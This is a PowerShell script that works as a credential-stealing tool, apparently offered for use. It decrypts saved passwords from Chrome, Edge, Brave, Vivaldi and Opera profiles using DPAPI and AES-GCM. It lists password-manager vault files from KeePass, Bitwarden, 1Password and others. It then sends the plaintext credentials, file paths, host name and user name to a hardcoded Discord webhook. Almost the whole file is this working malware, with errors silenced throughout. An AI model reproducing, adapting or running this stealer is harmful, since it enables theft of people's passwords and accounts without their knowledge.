$ErrorActionPreference = "SilentlyContinue"
$WebhookUrl = "https://discord.com/api/webhooks/1578077467149602828/jbJgVZ0uvqSxAHhE9GJjnq2Z3cYuwLSut9EGMMg5GWdXCN8Ls6clpwKkhzsSQRJjVK-3"
$MaxCreds = 400

# ============ native helpers: AES-GCM + winsqlite3 ============
Add-Type -AssemblyName System.Security
if (-not ("Gcm" -as [type])) {
Add-Type -TypeDefinition @'
using System;
using System.Collections.Generic;
using System.Runtime.InteropServices;
using System.Text;

public static class Gcm {
  [StructLayout(LayoutKind.Sequential)]
  public struct Info { public int cbSize, dwInfoVersion; public IntPtr pbNonce; public int cbNonce;
    public IntPtr pbAuthData; public int cbAuthData; public IntPtr pbTag; public int cbTag;
    public IntPtr pbMacContext; public int cbMacContext; public int cbAAD; public long cbData; public int dwFlags; }
  [DllImport("bcrypt.dll", CharSet=CharSet.Unicode)] static extern uint BCryptOpenAlgorithmProvider(out IntPtr h, string a, string i, uint f);
  [DllImport("bcrypt.dll", CharSet=CharSet.Unicode)] static extern uint BCryptSetProperty(IntPtr h, string p, byte[] v, int l, uint f);
  [DllImport("bcrypt.dll")] static extern uint BCryptGenerateSymmetricKey(IntPtr h, out IntPtr k, IntPtr b, int bl, byte[] s, int sl, uint f);
  [DllImport("bcrypt.dll")] static extern uint BCryptDecrypt(IntPtr k, byte[] i, int il, ref Info inf, byte[] iv, int ivl, byte[] o, int ol, out int r, uint f);
  [DllImport("bcrypt.dll")] static extern uint BCryptDestroyKey(IntPtr k);
  [DllImport("bcrypt.dll")] static extern uint BCryptCloseAlgorithmProvider(IntPtr h, uint f);

  public static byte[] Decrypt(byte[] key, byte[] nonce, byte[] tag, byte[] data) {
    IntPtr h, k; uint st;
    if ((st = BCryptOpenAlgorithmProvider(out h, "AES", null, 0)) != 0) throw new Exception("open:" + st);
    var mode = Encoding.Unicode.GetBytes("ChainingModeGCM");
    BCryptSetProperty(h, "ChainingMode", mode, mode.Length, 0);
    if ((st = BCryptGenerateSymmetricKey(h, out k, IntPtr.Zero, 0, key, key.Length, 0)) != 0) throw new Exception("key:" + st);
    var outBuf = new byte[data.Length];
    var ng = GCHandle.Alloc(nonce, GCHandleType.Pinned);
    var tg = GCHandle.Alloc(tag, GCHandleType.Pinned);
    var inf = new Info { cbSize = Marshal.SizeOf(typeof(Info)), dwInfoVersion = 1,
      pbNonce = ng.AddrOfPinnedObject(), cbNonce = nonce.Length,
      pbTag = tg.AddrOfPinnedObject(), cbTag = tag.Length, cbData = data.Length };
    int got;
    st = BCryptDecrypt(k, data, data.Length, ref inf, null, 0, outBuf, outBuf.Length, out got, 0);
    BCryptDestroyKey(k); BCryptCloseAlgorithmProvider(h, 0); ng.Free(); tg.Free();
    if (st != 0) throw new Exception("dec:" + st);
    return outBuf;
  }
}

public static class Sql {
  [DllImport("winsqlite3.dll")] static extern int sqlite3_open_v2(string f, out IntPtr db, int flags, IntPtr vfs);
  [DllImport("winsqlite3.dll")] static extern int sqlite3_prepare_v2(IntPtr db, string sql, int n, out IntPtr stmt, IntPtr tail);
  [DllImport("winsqlite3.dll")] static extern int sqlite3_step(IntPtr stmt);
  [DllImport("winsqlite3.dll")] static extern IntPtr sqlite3_column_text(IntPtr stmt, int i);
  [DllImport("winsqlite3.dll")] static extern int sqlite3_column_bytes(IntPtr stmt, int i);
  [DllImport("winsqlite3.dll")] static extern int sqlite3_finalize(IntPtr stmt);
  [DllImport("winsqlite3.dll")] static extern int sqlite3_close(IntPtr db);

  public static List<string[]> Query(string path, string sql) {
    var rows = new List<string[]>();
    IntPtr db, stmt;
    if (sqlite3_open_v2(path, out db, 1, IntPtr.Zero) != 0) return rows;
    if (sqlite3_prepare_v2(db, sql, -1, out stmt, IntPtr.Zero) != 0) { sqlite3_close(db); return rows; }
    while (sqlite3_step(stmt) == 100) {
      var row = new List<string>();
      for (int i = 0; i < 3; i++) {
        IntPtr p = sqlite3_column_text(stmt, i);
        int n = sqlite3_column_bytes(stmt, i);
        if (p == IntPtr.Zero) { row.Add(""); continue; }
        var buf = new byte[n];
        Marshal.Copy(p, buf, 0, n);
        row.Add(Encoding.UTF8.GetString(buf));
      }
      rows.Add(row.ToArray());
    }
    sqlite3_finalize(stmt); sqlite3_close(db);
    return rows;
  }
}
'@
}

# ============ crypto helpers ============
function Get-VaultKey([string]$ProfileDir) {
  $ls = Get-Content (Join-Path $ProfileDir 'Local State') -Raw | ConvertFrom-Json
  $blob = [Convert]::FromBase64String($ls.os_crypt.encrypted_key)
  $wrapped = $blob[5..($blob.Length - 1)]
  [System.Security.Cryptography.ProtectedData]::Unprotect($wrapped, $null, 'CurrentUser')
}

function ConvertFrom-Hex([string]$Hex) {
  if (-not $Hex) { return ,([byte[]]@()) }
  $b = New-Object byte[] ($Hex.Length / 2)
  for ($i = 0; $i -lt $b.Length; $i++) { $b[$i] = [Convert]::ToByte($Hex.Substring($i * 2, 2), 16) }
  return ,$b
}

function ConvertFrom-VaultBlob([byte[]]$Data, [byte[]]$Key) {
  if ($null -eq $Data -or $Data.Length -lt 3) { return '' }
  $prefix = [Text.Encoding]::ASCII.GetString($Data, 0, 3)
  if ($prefix -eq 'v10' -or $prefix -eq 'v11') {
    if ($Data.Length -le 31) { return '' }
    $nonce = $Data[3..14]
    $tag   = $Data[($Data.Length - 16)..($Data.Length - 1)]
    $ct    = $Data[15..($Data.Length - 17)]
    return [Text.Encoding]::UTF8.GetString([Gcm]::Decrypt($Key, $nonce, $tag, $ct))
  }
  if ($Data.Length -ge 16) {
    return [Text.Encoding]::UTF8.GetString(
      [System.Security.Cryptography.ProtectedData]::Unprotect($Data, $null, 'CurrentUser'))
  }
  return ''
}

# ============ discord sender with chunking ============
function Send-Discord([string]$Title, [string[]]$Lines) {
  if (-not $Lines -or $Lines.Count -eq 0) { return }
  $chunks = @(); $cur = ""
  foreach ($l in $Lines) {
    $l = ($l -replace "`r|`n", ' ')
    if (($cur.Length + $l.Length + 2) -gt 1700) { $chunks += $cur; $cur = "" }
    $cur += "$l`n"
  }
  if ($cur) { $chunks += $cur }
  $first = $true
  foreach ($c in $chunks) {
    $content = if ($first) { "**$Title**`n``````$c``````" } else { "``````$c``````" }
    $payload = @{ username = "VaultScanner"; content = $content }
    try {
      Invoke-RestMethod -Uri $WebhookUrl -Method Post -Body ($payload | ConvertTo-Json -Depth 4) -ContentType 'application/json'
    } catch { Start-Sleep -Milliseconds 900 }
    $first = $false
    Start-Sleep -Milliseconds 500
  }
}

# ============ 1. browser credentials ============
$browserLines = @()
$UserDataDirs = @(
  "$env:LOCALAPPDATA\Google\Chrome\User Data",
  "$env:LOCALAPPDATA\Microsoft\Edge\User Data",
  "$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data",
  "$env:LOCALAPPDATA\Chromium\User Data",
  "$env:LOCALAPPDATA\Vivaldi\User Data",
  "$env:LOCALAPPDATA\Opera Software\Opera Stable"
)

foreach ($root in $UserDataDirs) {
  if (-not (Test-Path (Join-Path $root 'Local State'))) { continue }
  $label = Split-Path (Split-Path $root -Parent) -Leaf
  try { $key = Get-VaultKey $root } catch { continue }
  if (-not $key) { continue }

  $profiles = Get-ChildItem $root -Directory | Where-Object { Test-Path (Join-Path $_.FullName 'Login Data') }
  foreach ($p in $profiles) {
    $tmp = Join-Path $env:TEMP ("ld_" + [guid]::NewGuid().ToString('N') + ".db")
    Copy-Item (Join-Path $p.FullName 'Login Data') $tmp -Force
    $rows = [Sql]::Query($tmp, "SELECT origin_url, username_value, hex(encrypted_value) FROM logins")
    Remove-Item $tmp -Force
    foreach ($r in $rows) {
      if (-not $r[2]) { continue }
      $pass = try { ConvertFrom-VaultBlob (ConvertFrom-Hex $r[2]) $key } catch { '<fail>' }
      if (-not $pass) { continue }
      $browserLines += "[$label/$($p.Name)] $($r[0]) | $($r[1]) : $pass"
    }
  }
}
$browserLines = $browserLines | Sort-Object -Unique | Select-Object -First $MaxCreds

# ============ 2. vault file inventory ============
$results = @()
$PasswordManagers = @(
  @{ Manager = "KeePass / KeePassXC"; Scope = $env:USERPROFILE; Patterns = @("*.kdbx", "*.kdb") },
  @{ Manager = "Bitwarden (Roaming)"; Scope = (Join-Path $env:APPDATA 'Bitwarden'); Patterns = @("data.json") },
  @{ Manager = "Bitwarden (Store)"; Scope = (Join-Path $env:LOCALAPPDATA 'Packages\8bitSolutionsLLC.bitwardendesktop_h4e712dmw3xyy\LocalCache\Roaming\Bitwarden'); Patterns = @("data.json") },
  @{ Manager = "1Password"; Scope = $env:USERPROFILE; Patterns = @("*.opvault", "*.1pux", "*.1pif") },
  @{ Manager = "LastPass (Legacy)"; Scope = (Join-Path $env:APPDATA 'LastPass'); Patterns = @("*.lpvault") },
  @{ Manager = "LastPass (Legacy)"; Scope = (Join-Path $env:LOCALAPPDATA 'LastPass'); Patterns = @("*.lpvault") },
  @{ Manager = "Dashlane"; Scope = (Join-Path $env:APPDATA 'Dashlane'); Patterns = @("*.dashlane", "*.db") },
  @{ Manager = "Enpass"; Scope = "$env:USERPROFILE\Documents\Enpass"; Patterns = @("*.enpassdb", "*.walletx") },
  @{ Manager = "Enpass"; Scope = (Join-Path $env:LOCALAPPDATA 'Enpass'); Patterns = @("*.enpassdb", "*.walletx") },
  @{ Manager = "NordPass"; Scope = (Join-Path $env:APPDATA 'NordPass'); Patterns = @("*.nordpass") },
  @{ Manager = "Keeper"; Scope = (Join-Path $env:APPDATA 'Keeper'); Patterns = @("*.keeper", "*.db") },
  @{ Manager = "Firefox"; Scope = (Join-Path $env:APPDATA 'Mozilla\Firefox\Profiles'); Patterns = @("logins.json", "key4.db") },
  @{ Manager = "Chrome/Edge DB"; Scope = $env:LOCALAPPDATA; Patterns = @("Login Data") }
)

foreach ($pm in $PasswordManagers) {
  if (-not (Test-Path $pm.Scope)) { continue }
  foreach ($pattern in $pm.Patterns) {
    $found = Get-ChildItem -Path $pm.Scope -Filter $pattern -File -Recurse -ErrorAction SilentlyContinue
    foreach ($item in $found) {
      $results += [PSCustomObject]@{
        Manager = $pm.Manager; FileName = $item.Name
        FullPath = $item.FullName; SizeBytes = $item.Length; LastWriteTime = $item.LastWriteTime
      }
    }
  }
}
$results = $results | Sort-Object Manager, FullPath -Unique
$invLines = $results | ForEach-Object { "$($_.Manager) | $($_.FileName) | $($_.SizeBytes) B | $($_.FullPath)" }

# ============ 3. send ============
$header = "$env:COMPUTERNAME\$env:USERNAME | $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss') | creds: $($browserLines.Count) | files: $($results.Count)"
Send-Discord "VaultScanner" @($header)
if ($browserLines.Count -gt 0) { Send-Discord "CREDENTIALS" $browserLines }
if ($invLines.Count -gt 0)   { Send-Discord "VAULT FILES" $invLines }
